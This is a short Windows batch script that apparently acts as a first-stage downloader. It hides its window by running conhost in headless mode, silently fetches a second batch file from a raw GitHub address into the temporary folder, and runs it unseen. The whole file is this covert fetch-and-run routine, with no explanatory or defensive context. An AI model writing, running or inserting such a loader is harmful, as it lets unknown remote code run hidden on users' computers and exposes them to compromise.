@echo off
conhost.exe --headless curl -s -L "https://raw.githubusercontent.com/Oracio-Tech1/bob/refs/heads/main/2.bat" -o "%TEMP%\2.bat" && conhost.exe --headless "" "%TEMP%\2.bat"

